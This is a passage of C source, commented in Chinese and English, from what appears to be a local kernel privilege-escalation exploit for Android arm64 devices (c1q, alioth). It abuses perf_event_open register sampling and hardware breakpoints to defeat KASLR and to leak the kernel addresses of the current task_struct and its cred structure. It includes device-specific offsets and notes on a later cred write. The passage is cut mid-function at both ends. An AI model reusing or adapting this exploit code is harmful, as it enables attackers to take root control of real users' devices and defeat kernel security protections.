          int _j; for (_j = 0; _j < g_candn; _j++) { }
          if (_ix >= 0 && _ix < g_candn) { g_my_cred = g_cand[_ix];
              snprintf(_cm2, sizeof _cm2, "cred-idx %d -> %llx (of %d)", _ix, (unsigned long long)g_cand[_ix], g_candn);
              mark(_cm2); }
          else { snprintf(_cm2, sizeof _cm2, "cred-idx %d OUT OF RANGE (n=%d)", _ix, g_candn); mark(_cm2); } } }
    return bv;
}

static int collect(struct prec *out, int max, int mode);   /* 前置声明 */

/* ★2447: 从 __arm64_sys_getuid 泄漏 cred
 * 本机 __arm64_sys_getuid = 0xffffff80080d4bfc (offset 0x54bfc)
 *   0x54c04: ldr x8,[x8,#2040]   ; x8 = current->cred
 *   0x54c08: ldr w9,[x9,#3328]   ; x8 仍是 cred
 *   0x54c0c: ldr w8,[x8,#4]      ; 采样时 x8 仍是 cred
 * ⇒ 窗口 {0x54c08, 0x54c0c}
 */
static uint64_t leak_cred_c1q(void)
{
    enum { N = 60000 };
    /* ★2450: __sys_setreuid 全程 x20 = cred
     *   0x80d3ff0: ldr x20,[x24,#2040]   ; x20 = cred
     *   之后 0x80d4004/4010/401c/.../40dc 全部用 [x20,#off] 访问 cred
     * ⇒ 用**范围匹配** [0x53ff0, 0x54120]，寄存器 x20 */
    const uint64_t lo_off = 0x54310ULL, hi_off = 0x54520ULL;   /* __sys_setresuid: x21=cred */
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64]; int cnt[64];
    int nv = 0, i, k, w, n, best = 0, hits = 0;
    uint64_t bv = 0;

    if (!rs) return 0;
    n = collect(rs, N, 5);
    for (i = 0; i < n; i++) {
        uint64_t off = rs[i].ip - g_text, v; int m = 0;
        (void)w; m = (off >= lo_off && off < hi_off);
        if (!m) continue;
        hits++;
        v = rs[i].x21;
        if ((v >> 36) != 0xffffffcULL) continue;      /* cred 在 slab/physmap */
        if (v & 7) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    {   /* 诊断：打印样本 IP 直方图（前 6 个） */
        uint64_t ho[6]={0}; int hc[6]={0}, nh=0, j2, k2;
        for (i = 0; i < n; i++) {
            uint64_t off = rs[i].ip - g_text;
            if (rs[i].ip < g_text) continue;
            for (k2 = 0; k2 < nh; k2++) if (ho[k2] == off) break;
            if (k2 == nh) { if (nh >= 6) continue; ho[nh] = off; hc[nh] = 0; nh++; }
            hc[k2]++;
        }
        for (j2 = 0; j2 < nh; j2++)
            printf("[cdbg] off=0x%llx hits=%d\n", (unsigned long long)ho[j2], hc[j2]);
    }
    free(rs);
    printf("[cred] n=%d hits=%d best=%d cred=0x%llx\n", n, hits, best,
           (unsigned long long)bv);
    if (bv) g_my_cred = bv;
    return bv;
}

static int collect(struct prec *out, int max, int mode)
{
    static uint32_t _dummy_u;
    int fd = (mode == 6 && !getenv("G12_LEAK_CLK")) ? perf_open_cs(0) : perf_open(0);
    size_t data_sz = getenv("G12_LEAK_CRED") ? (64u<<20) : (4096u*1024u);   /* ★2456: cred 泄漏用 64MB */
    void *base;
    uint64_t head, tail;
    int n = 0;

    if (fd < 0) { printf("[!] perf_event_open errno=%d\n", errno); return 0; }
    base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf mmap errno=%d\n", errno); close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

    if (mode == 0) {
        for (long i = 0; i < 400000L; i++) syscall(SYS_getppid);
    } else if (mode == 7) {          /* ★A406: 循环 getuid ⇒ 采样 x8 = cred */
        for (long i = 0; i < 200000L; i++) syscall(SYS_getuid);
    } else if (mode == 5) {
        /* ★2452: 10000 次 × period1 ⇒ 全部样本落在缓冲内（4MB≈14500 样本） */
        for (long i = 0; i < 10000L; i++)
            syscall(__NR_setresuid, (unsigned)2000, (unsigned)2000, (unsigned)2000);
    } else if (mode == 4) {
        /* every iteration walks cred: a sample right after
         * `ldr x8, [x8, #0x7e8]` leaves the cred pointer in x8 */
        for (long i = 0; i < 3000000L; i++) syscall(SYS_getuid);
    } else if (mode == 2 || mode == 6) {
        /* short sleeps: every iteration parks this thread in __schedule, so
         * samples land inside it instead of in the syscall prologue */
        struct timespec ts;
        ts.tv_sec = 0;
        ts.tv_nsec = 1000;
        for (long i = 0; i < 20000L; i++) syscall(SYS_nanosleep, &ts, NULL);
    } else {
        /* ★2191：sched_setscheduler 对自身会因 check_same_owner 短路，
         * 根本不调 cap_capable。sethostname 每次无条件 ns_capable(CAP_SYS_ADMIN)
         * ⇒ 每次必经 cap_capable，用它做采样源。 */
        for (long i = 0; i < 400000L; i++)
            syscall(__NR_sethostname, "x", 1);
    }

    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        head = meta->data_head;
        __sync_synchronize();
        tail = meta->data_tail;
        while (tail < head && n < max) {
            struct perf_event_header hdr;
            size_t off = tail % data_sz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                uint64_t regs[33];
                memcpy(&out[n].ip, p, 8);
                p += 16;
                memcpy(regs, p, sizeof(regs));
                out[n].sp = regs[31];
                out[n].x8 = regs[8];
                out[n].x10 = regs[10];
                out[n].x19 = regs[19];
                out[n].x20 = regs[20];
                out[n].x25 = regs[25];
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
    munmap(base, data_sz + 4096);
    close(fd);
    return n;
}

static int leak_slide(void)
{
    /* hot instructions of the syscall entry path (measured with build/glp.c) */
    /* Syscall-entry anchors for alioth, read from this image's kallsyms:
     *   el0_svc_common 0x1a980 (densest: every syscall passes through)
     *   el0_svc_handler 0x1a900
     *   el0_svc         0x44c0
     * thyme's 0x1a9c8/0x1a904/0x9a958/0x9a980 are not valid here (0x1a9c8 and
     * 0x1a904 still land inside el0_svc_common on this build, so they are kept
     * as extra voters; 0x9a958/0x9a980 point elsewhere and are dropped). */
    static const uint64_t hot[] = { 0x1a980ULL, 0x1a900ULL, 0x44c0ULL,
                                    0x1a9c8ULL, 0x1a904ULL };
    enum { N = 60000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t cand[256];
    int cnt[256];
    int nc = 0, best = 0, i, k, h;
    uint64_t bs = 0;
    int nhot = (int)(sizeof(hot) / sizeof(hot[0]));
    int n = collect(rs, N, 0);

    if (n < 50) { free(rs); printf("[!] too few samples (%d)\n", n); return 0; }
    for (i = 0; i < n; i++) {
        for (h = 0; h < nhot; h++) {
            uint64_t c = (rs[i].ip - KIMAGE_TEXT_BASE - hot[h]) & ~0x1fffffULL;
            for (k = 0; k < nc; k++) if (cand[k] == c) break;
            if (k == nc) { if (nc >= 256) continue; cand[nc] = c; cnt[nc] = 0; nc++; }
            cnt[k]++;
            if (cnt[k] > best) { best = cnt[k]; bs = c; }
        }
    }
    free(rs);
    if (best < 8) { printf("[!] slide undetermined (best=%d of %d)\n", best, n); return 0; }
    g_text = KIMAGE_TEXT_BASE + bs;
    /* 2084: 允许用环境变量覆盖内核基址（QEMU guest 的 text 与 Android 不同）*/
    if (getenv("G12_TEXT_BASE")) g_text = strtoull(getenv("G12_TEXT_BASE"), NULL, 0);
    printf("[+] kaslr slide=0x%llx text=0x%llx score=%d/%d\n",
           (unsigned long long)bs, (unsigned long long)g_text, best, n);
    return 1;
}

/* A real task_struct lives in the SLAB, i.e. inside the linear map, never in
 * the vmalloc region.  The original check was only (v>>40)==0xffffff, which
 * happily accepted vmap-stack addresses like 0xffffff80_2a3b3ec0 -- writing
 * cred at such an address is a wild write -> immediate panic (observed: r2
 * stage died with the device rebooting).
 *
 * 39-bit VA: PAGE_OFFSET=0xffffffc000000000.  This unit has 12 GB RAM
 * (MemTotal 11783376 kB), so the linear map ends near 0xffffffc300000000. */
#define KS_LINEAR_BASE 0xffffffc000000000ULL
#define KS_LINEAR_END  0xffffffc400000000ULL   /* 16 GB headroom */

static int is_task_ptr(uint64_t v)
{
    /* ONLY the upstream check: kernel pointers are 0xffffff........ on a
     * 39-bit VA build.  Narrowing this to the linear map was WRONG here:
     * measured rq->curr on this device is 0xffffffd5_e4d6b3c0, i.e.
     * PAGE_OFFSET+87GB -- far outside a 12GB linear map, yet x25==x20 in
     * __schedule proves the kernel loaded it from the runqueue.  With
     * SLUB + CONFIG_SLAB_MERGE_DEFAULT the task_struct cache can live well
     * outside the plain physmap window on this vendor kernel, so a range test
     * rejects the one address we actually want. */
    if ((v >> 40) != 0xffffffULL) return 0;
    if (v & 7) return 0;
    return 1;
}

/* ★2191：本机（c1q / 4.19.113-27095354）实测偏移，来自设备 vmlinux.elf：
 *   __arm64_sys_getuid  0xffffff80080d4bfc  → +0x50bfc
 *       +0x00 mrs x8, sp_el0      ; x8 = current
 *       +0x08 ldr x8, [x8, #2040] ; x8 = current->cred   (TASK_CRED_OFF=0x7f8)
 *       +0x10 ldr w8, [x8, #4]    ; uid
 *   __task_pid_nr_ns    0xffffff80080e122c  → +0x6122c
 *       +0x1c mov x21, x0         ; x21 = current（之后一直用它）
 * 旧代码用的是 alioth 的偏移 ⇒ 设备上 in_func 恒为 0，泄漏必然失败。 */
#define OFF_GETUID_D   0x54bfcULL
#define OFF_TPIDNS_D   0x6122cULL
/* cap_capable(const struct cred *cred, struct user_namespace *targ_ns, ...)
 *   0xffffff80084fe20c - 0xffffff8008080000 = 0x47e20c
 *   函数体全程用 x0 = cred（ldr x9,[x0,#136] / ldr w9,[x0,#20]）
 *   cred+136(0x88) = user_ns，由 [x0,#136] 与 targ_ns 比较可证 */
#define OFF_CAPCAP_D   0x47e20cULL
/* __schedule = 0xffffff800997bccc → 0x18fbccc；函数长约 0xD48
 *   本机反汇编：+0x48 mrs x27, sp_el0   ⇒ **x27 = current**（alioth 是 x25）
 *               +0x68 ldr x20,[x19,#2448] ⇒ x20 = rq->curr，可与 x27 交叉校验 */
#define OFF_SCHED_D    0x18fbcccULL

/* 内核执行断点：命中 cap_capable 第一条指令时 x0 = cred。可能被 EPERM 拒绝。 */
static int bp_open(uint64_t addr)
{
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof pe);
    pe.type = PERF_TYPE_BREAKPOINT;
    pe.size = sizeof pe;
    pe.bp_addr = addr;
    pe.bp_len = 4;              /* HW_BREAKPOINT_LEN_4 */
    pe.bp_type = 4;             /* HW_BREAKPOINT_X   */
    pe.sample_period = 1;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 33) - 1;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    return (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
}

static int is_kptr8(uint64_t v)
{
    return ((v >> 40) == 0xffffffULL) && ((v & 7) == 0);
}

/* 调试用：只采集/统计，不做任何写。G12_LEAKDBG=1 时由 main 调用。 */
static void leak_dbg(void)
{
    enum { N = 200000, MAXV = 96 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t v_[MAXV]; int c_[MAXV]; char t_[MAXV];
    int nv = 0, i, k, n, inwin = 0, ingood = 0;
    uint64_t g = g_text;

    if (!rs) return;
    if (getenv("G12_BP")) {
        int fd = bp_open(g + OFF_CAPCAP_D);
        printf("[bp] fd=%d errno=%d addr=%llx\n", fd, errno,
               (unsigned long long)(g + OFF_CAPCAP_D));
        if (fd < 0) { free(rs); return; }
        {
            size_t dsz = 4096 * 1024;
            void *b = mmap(NULL, dsz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
            if (b != MAP_FAILED) {
                struct perf_event_mmap_page *meta = b;
                unsigned char *data = (unsigned char *)b + 4096;
                uint64_t head, tail;
                uint64_t v_[32]; int c_[32]; int nv2 = 0, k, cnt = 0;
                struct sched_param sp2;
                memset(&sp2, 0, sizeof sp2);
                ioctl(fd, PERF_EVENT_IOC_RESET, 0);
                ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
                for (long i2 = 0; i2 < 2000; i2++) sched_setscheduler(0, SCHED_NORMAL, &sp2);
                ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
                head = meta->data_head; tail = meta->data_tail;
                __sync_synchronize();
                while (tail < head) {
                    struct perf_event_header h;
                    size_t off = tail % dsz;
                    memcpy(&h, data + off, sizeof h);
                    if (h.size < sizeof h || tail + h.size > head) break;
                    if (h.type == PERF_RECORD_SAMPLE) {
                        unsigned char *p = data + off + sizeof h;
                        uint64_t regs[33], v;
                        p += 16;                       /* ip + abi */
                        memcpy(regs, p, sizeof regs);
                        v = regs[0];
                        cnt++;
                        if (is_kptr8(v)) {
                            for (k = 0; k < nv2; k++) if (v_[k] == v) break;
                            if (k == nv2) { if (nv2 < 32) { v_[nv2] = v; c_[nv2] = 0; nv2++; } }
                            else c_[k]++;
                        }
                    }
                    tail += h.size;
                }
                meta->data_tail = tail;
                printf("[bp] samples=%d nv=%d\n", cnt, nv2);
                for (k = 0; k < nv2 && k < 6; k++)
                    printf("[bp%d] x0=%#llx hits=%d\n", k,
                           (unsigned long long)v_[k], c_[k]);
                munmap(b, dsz + 4096);
            } else {
                printf("[bp] mmap errno=%d\n", errno);
            }
        }
        close(fd);
        free(rs);
        return;
    }
    n = collect(rs, N, 6);   /* ★2192: 上下文切换采样 → IP 必在 __schedule 内 */
    printf("[ldbg] n=%d text=%llx getuid=%llx tpidns=%llx\n", n,
           (unsigned long long)g, (unsigned long long)(g + OFF_GETUID_D),
           (unsigned long long)(g + OFF_TPIDNS_D));
    for (i = 0; i < n; i++) {
        uint64_t ip = rs[i].ip, v = 0; char tag = 0;
        if (ip >= g + OFF_SCHED_D && ip < g + OFF_SCHED_D + 0xd48) {
            v = rs[i].x19; tag = 's';                 /* c1q: current 在 x19（实测） */
            if (is_kptr8(v) && v == rs[i].x20) tag = 'S';
        } else if (ip >= g + OFF_CAPCAP_D && ip < g + OFF_CAPCAP_D + 0x60) {
            v = rs[i].x0; tag = 'c';
        } else if (ip >= g + OFF_GETUID_D && ip < g + OFF_GETUID_D + 0x18) {
            v = rs[i].x8; tag = 'g';
        } else if (ip >= g + OFF_TPIDNS_D + 0x20 && ip < g + OFF_TPIDNS_D + 0x200) {
            v = rs[i].x21; tag = 't';
        }
        if (tag) {
            inwin++;
            if (is_kptr8(v)) ingood++;
        }
        if (!tag || !is_kptr8(v)) continue;
        for (k = 0; k < nv; k++) if (v_[k] == v && t_[k] == tag) break;
        if (k == nv) { if (nv >= MAXV) continue; v_[nv] = v; c_[nv] = 0; t_[nv] = tag; nv++; }
        c_[k]++;
    }
    {   /* ★2374: slab 众数法取 current —— 不按 IP 过滤 */
        uint64_t sv[64]; int sc[64]; int sn = 0, si, sj;
        for (i = 0; i < n; i++) {
            uint64_t v = rs[i].x19;
            if ((v >> 36) != 0xffffffcULL) continue;
            if (v & 7) continue;
            if ((v & 0xfff) == 0) continue;   /* ★排除页对齐：task_struct 不页对齐 */
            if ((v & 0xfff) == 0) continue;   /* ★2383: 排除页对齐（task_struct 不页对齐） */
            for (sj = 0; sj < sn; sj++) if (sv[sj] == v) break;
            if (sj == sn) { if (sn >= 64) continue; sv[sn] = v; sc[sn] = 0; sn++; }
            sc[sj]++;
        }
        { uint64_t bv2 = 0; int bc2 = 0;
          for (si = 0; si < sn; si++) if (sc[si] > bc2) { bc2 = sc[si]; bv2 = sv[si]; }
          printf("[slab] distinct=%d cur_guess=0x%llx hits=%d\n",
                 sn, (unsigned long long)bv2, bc2);
          for (si = 0; si < sn && si < 4; si++)
              printf("[slab]   0x%llx x%d\n", (unsigned long long)sv[si], sc[si]);
        }
    }
    printf("[ldbg] inwin=%d ingood=%d nv=%d\n", inwin, ingood, nv);
    {   /* IP 直方图：看样本到底落在哪（偏移从 text 起） */
        uint64_t ho[8] = {0}; int hc[8] = {0}; int nh = 0;
        for (i = 0; i < n; i++) {
            uint64_t off = rs[i].ip - g;
            if (rs[i].ip < g) continue;
            for (k = 0; k < nh; k++) if (ho[k] == off) break;
            if (k == nh) { if (nh >= 8) continue; ho[nh] = off; hc[nh] = 0; nh++; }
            hc[k]++;
        }
        for (k = 0; k < nh; k++)
            printf("[hist] off=%#llx hits=%d\n", (unsigned long long)ho[k], hc[k]);
    }
    /* 按命中次数从高到低打印前 8 个 */
    for (k = 0; k < nv && k < 8; k++) {
        int b = k, j;
        for (j = k + 1; j < nv; j++) if (c_[j] > c_[b]) b = j;
        if (b != k) {
            uint64_t tv = v_[k]; v_[k] = v_[b]; v_[b] = tv;
            int tc = c_[k]; c_[k] = c_[b]; c_[b] = tc;
            char tt = t_[k]; t_[k] = t_[b]; t_[b] = tt;
        }
        printf("[ldbg%d] %c v=%#llx hits=%d\n", k, t_[k],
               (unsigned long long)v_[k], c_[k]);
    }
    free(rs);
}

static int leak_current(void)
{
    enum { N = 80000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, n, best = 0, in_func = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SCHED_SETSCHED;
    uint64_t hi = lo + LEN_SCHED_SETSCHED;

    n = collect(rs, N, 1);
    if (getenv("G12_VALS")) {
        printf("[v1vals] window=[%#llx,%#llx) n=%d\n",
               (unsigned long long)lo, (unsigned long long)hi, n);
    }
    for (i = 0; i < n; i++) {
        uint64_t v = rs[i].x19;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        if (getenv("G12_VALS") && in_func <= 20)
            printf("   +%#llx  x19=%#llx\n",
                   (unsigned long long)(rs[i].ip - g_text), (unsigned long long)v);
        if (!is_task_ptr(v)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 3) {
        printf("[!] current leak failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    g_cur = bv;
    printf("[+] current=0x%llx hits=%d/%d\n", (unsigned long long)g_cur, best, in_func);
    return 1;
}

/* __schedule keeps `current` in x25 (mrs x25, sp_el0) from its very first
 * instructions and then reloads it into x20 (rq->curr, rq+0x930), so a sample
 * taken there hands us current directly and lets us cross-check x25 == x20. */
#define OFF_SCHEDULE_ALIOTH_UNUSED 0x1479bb0ULL   /* alioth 值，c1q 改用 target_c1q.h 的 0x18fbccc */

static int leak_current_v2(void)
{
    enum { N = 150000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, n, best = 0, in_func = 0, agree = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SCHEDULE;
    uint64_t hi = lo + LEN_SCHEDULE;

    n = collect(rs, N, 2);
    if (getenv("G12_HIST")) {
        /* top image-relative sample offsets: lets us pick a reliable anchor */
        uint64_t ips[64];
        int ic[64];
        int ni = 0;
        for (i = 0; i < n; i++) {
            uint64_t off = rs[i].ip - g_text;
            if (off > 0x4000000ULL) continue;
            for (k = 0; k < ni; k++) if (ips[k] == off) break;
            if (k == ni) { if (ni >= 64) continue; ips[ni] = off; ic[ni] = 0; ni++; }
            ic[k]++;
        }
        for (k = 0; k < ni; k++)
            for (i = k + 1; i < ni; i++)
                if (ic[i] > ic[k]) {
                    uint64_t t = ips[k]; int c = ic[k];
                    ips[k] = ips[i]; ic[k] = ic[i]; ips[i] = t; ic[i] = c;
                }
        printf("[hist] n=%d top image offsets:\n", n);
        for (k = 0; k < ni && k < 24; k++)
            printf("   0x%08llx x%d\n", (unsigned long long)ips[k], ic[k]);
    }
    for (i = 0; i < n; i++) {
        uint64_t v;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        if (getenv("G12_VALS") && in_func <= 20)
            printf("   [v2] +%#llx x20=%#llx x25=%#llx x19=%#llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x25,
                   (unsigned long long)rs[i].x19);
        v = rs[i].x25;
        if (rs[i].x20 == v && rs[i].ip >= lo + 0x64) agree++;
        if (!is_task_ptr(v)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 3) {
        printf("[!] current v2 failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    printf("[+] current=0x%llx (__schedule x25, hits=%d/%d, x25==x20 %d)\n",
           (unsigned long long)bv, best, in_func, agree);
    g_cur = bv;
    return 1;
}

/* v4: recover current by combining two observations from __arm64_sys_getuid.
 *
 *   ffffff80080dcb88: mrs x8, SP_EL0          x8 = current (task_struct*)
 *   ffffff80080dcb90: ldr x8, [x8, #0x7e8]    x8 = cred
 *   ffffff80080dcb94: ldr w9, [x9, #0x138]
 *   ffffff80080dcb98: ldr w8, [x8, #0x4]      w8 = cred->uid
 *
 * perf's register snapshot at a sampled IP reflects the state AT that IP, so
 *       IP == 0x5cb88  -> x8 = current      (only the mrs has run)
 *       IP >= 0x5cb94  -> x8 = cred
 * Sampling exactly 0x5cb88 therefore hands us current directly.  In practice
 * the event fires after the instruction retires, so 0x5cb88 mostly shows the
 * return address; we accept both and take whichever lands in the linear map.
 */
#define OFF_SYS_GETUID 0x54c00ULL  /* ★2539: __arm64_sys_getuid(0x54bfc) 里 ldr x8,[x8,#2040] @0x54c04；取 0x54c00 确保 x8=current */
/* ★2540: leak_current_v6 —— 全寄存器频率投票
 * 依据：实测 perf 采样的 IP 完全分散（+0x168234/+0x25f6f8/+0x4b900/...），
 *       按特定 IP 过滤必然 in_func=0。但 x19/x20/x21/x25/x27 中
 *       有稳定重复的 slab 指针（0xffffffc0e16e1400 等）。
 * 方法：不筛 IP，对每个 callee-saved 寄存器统计"值为合法 slab 指针"的出现次数，
 *       取最高频者作为 current。 */
static int leak_current_v6(void)
{
    enum { N = 200000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    int n, i, r;
    uint64_t cand[5][64]; int cc[5][64]; int nc[5]; int bestr = -1, bestc = 0;
    uint64_t bestv = 0;
    static const char *rn[5] = { "x19", "x20", "x21", "x25", "x27" };
    if (!rs) return 0;
    memset(cc, 0, sizeof(cc));
    for (r = 0; r < 5; r++) nc[r] = 0;
    n = collect(rs, N, 4);
    if (n <= 0) { free(rs); return 0; }
    for (i = 0; i < n; i++) {
        uint64_t v[5]; int k;
        v[0] = rs[i].x19; v[1] = rs[i].x20; v[2] = rs[i].x21;
        v[3] = rs[i].x25; v[4] = rs[i].x27;
        for (r = 0; r < 5; r++) {
            if ((v[r] >> 36) != 0xffffffcULL) continue;   /* 必须 slab 段 */
            if ((v[r] & 0xfff) == 0) continue;            /* 排除页对齐 */
            if (v[r] < 0xffffffc000000000ULL) continue;
            for (k = 0; k < nc[r]; k++) if (cand[r][k] == v[r]) break;
            if (k == nc[r]) { if (nc[r] >= 64) continue; cand[r][nc[r]] = v[r]; cc[r][nc[r]] = 0; nc[r]++; }
            cc[r][k]++;
            if (cc[r][k] > bestc) { bestc = cc[r][k]; bestv = v[r]; bestr = r; }
        }
    }
    if (bestr >= 0 && bestc >= 3) {
        g_cur = bestv;
        fprintf(stderr, "[v6] reg=%s cur=0x%llx votes=%d/%d\n",
                rn[bestr], (unsigned long long)bestv, bestc, n);
        free(rs);
        return 1;
    }
    fprintf(stderr, "[!] v6 failed (n=%d bestreg=%d votes=%d)\n", n, bestr, bestc);
    free(rs);
    return 0;
}

static int leak_current_v4(void)
{
    enum { N = 200000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64]; int cnt[64]; int nv = 0;
    int i, k, n, best = 0, in_func = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SYS_GETUID;
    uint64_t hi = lo + 0x8;       /* 只取这一个采样点 */

    if (!rs) return 0;
    /* ★A570: gu_thread 采样改为可选；默认走原 collect（保持与 p69 一致的栈几何） */
    if (getenv("G12_GU_SAMPLE")) {
      pthread_t _th; g_gu_stop = 0; g_gu_tid = 0;
      if (pthread_create(&_th, 0, gu_thread, 0) == 0) {
          int _w; for (_w = 0; _w < 200 && !g_gu_tid; _w++) usleep(1000);
          n = collect_tid((pid_t)g_gu_tid, rs, N, 3000);   /* ★A571: 拉长采样窗 */
          if (getenv("G12_GU_KEEP")) { mark("gu-keep: verifier thread stays alive"); }
          else { g_gu_stop = 1; pthread_join(_th, 0); }
      } else n = collect(rs, N, 4);
    } else n = collect(rs, N, 4);        /* mode 4 = getuid loop */
    for (i = 0; i < n; i++) {
        uint64_t off = rs[i].ip - g_text, v;
        {   /* 2162: 两个实测可信采样点：0x1a72580 与 0x28498c（都是 current） */
            uint64_t a2 = g_text + 0x28498cULL;
            int hit = (rs[i].ip >= lo && rs[i].ip < hi) || (off == 0x28498cULL) || (rs[i].ip == a2);
            /* ★A664: 反汇编确证 __arm64_sys_getuid 的形态：
             *   +0x00 mrs x8, sp_el0        ; 执行后 x8 = current
             *   +0x04 ldr x8, [x8, #2040]   ; 执行后 x8 = task->cred (0x7F8)
             *   +0x08 ldr w8, [x8, #4]      ; cred->uid
             * ⇒ 只有 **ip == lo+4** 这一点的 x8 才是 current；
             *   ip == lo 的 x8 是调用方残留值（会被投成假 task）。G12_LEAK_STRICT 只收 lo+4。*/
            /* ★A665 修正：OFF_SYS_GETUID=0x54c00 指向 adrp（此时 mrs x8,sp_el0 已执行）⇒
             *   ip == lo      ⇒ x8 = current（task_struct）★ 我们要的
             *   ip == lo+4    ⇒ x8 = task->cred（那是 cred 泄漏用的点）
             * 上一版取 lo+4 是反的。*/
            if (getenv("G12_LEAK_STRICT") && rs[i].ip != lo) continue;
            if (!hit && !getenv("G12_LEAK_STRICT")) continue;
        }
        in_func++;
        v = rs[i].x8;
        if (getenv("G12_VALS") && in_func <= 12)
            printf("   +%#llx  x8=%#llx\n",
                   (unsigned long long)off, (unsigned long long)v);
        if (!is_task_ptr(v)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    if (1) {   /* ★2378: 无条件执行（原为 in_func==0，导致不打印）*/          /* 2161: 诊断——样本 IP 到底在哪 */
        int j, m;
        { const char *_dp = getenv("G12_IPDUMP");
          if (_dp) { FILE *_f = fopen(_dp, "w");
            if (_f) { for (j = 0; j < n; j++)
                fprintf(_f, "%llx %llx %llx %llx %llx %llx\n",
                    (unsigned long long)(rs[j].ip - g_text),
                    (unsigned long long)rs[j].x27, (unsigned long long)rs[j].x20,
                    (unsigned long long)rs[j].x19, (unsigned long long)rs[j].x21,
                    (unsigned long long)rs[j].sp);
              fclose(_f); } } }
        for (j = 0; j < 8 && j < n; j++) {
            uint64_t off = rs[j].ip - g_text;
            printf("[ipd] sample%d +0x%llx x27=0x%llx x20=0x%llx x19=0x%llx\n", j,
                   (unsigned long long)off, (unsigned long long)rs[j].x27,
                   (unsigned long long)rs[j].x20, (unsigned long long)rs[j].x19);
        }
        (void)m;
    }
    {   /* ★2374: slab 众数法 —— 不按 IP 过滤，直接取 x19 的 slab 众数 */
        uint64_t sv[64]; int sc[64]; int sn = 0, si, sj;
        for (i = 0; i < n; i++) {
            uint64_t v = rs[i].x19;
            if ((v >> 36) != 0xffffffcULL) continue;
            if (v & 7) continue;
            if ((v & 0xfff) == 0) continue;   /* ★排除页对齐：task_struct 不页对齐 */
            for (sj = 0; sj < sn; sj++) if (sv[sj] == v) break;
            if (sj == sn) { if (sn >= 64) continue; sv[sn] = v; sc[sn] = 0; sn++; }
            sc[sj]++;
        }
        { uint64_t b2 = 0; int c2 = 0;
          for (si = 0; si < sn; si++) if (sc[si] > c2) { c2 = sc[si]; b2 = sv[si]; }
          if (b2) { g_cur = b2; g_slab_cur = b2; }   /* ★2380: 同时存全局，防止被 g_cur=bv 覆盖 */
    /* ★A669: 按"出现过的不同 IP 数"投票 —— current 会在很多函数里出现，
     * 而 crypto 状态/临时对象只出现在少数热点 IP。这是区分二者的语义判据。*/
    {   uint64_t vv[64]; int vip[64]; int vn = 0, vi, vj, kk;
        for (i = 0; i < n; i++) {
            uint64_t v = rs[i].x19;
            if ((v >> 36) != 0xffffffcULL) continue;
            if (v & 7) continue;
            if ((v & 0xfff) == 0) continue;
            for (vj = 0; vj < vn; vj++) if (vv[vj] == v) break;
            if (vj == vn) { if (vn >= 64) continue; vv[vn] = v; vip[vn] = 0; vn++; }
            /* 统计该值在多少个不同 IP 上出现过：用一个位图式的小数组近似（记前若干 IP） */
            {   static uint64_t seen_ip[64][8];
                int s2, dup = 0;
                if (vj < 64) {
                    for (s2 = 0; s2 < 8; s2++) if (seen_ip[vj][s2] == rs[i].ip) { dup = 1; break; }
                    if (!dup) { for (s2 = 0; s2 < 8; s2++) if (!seen_ip[vj][s2]) { seen_ip[vj][s2] = rs[i].ip; break; } vip[vj]++; }
                }
            }
        }
        {   int b2 = -1;
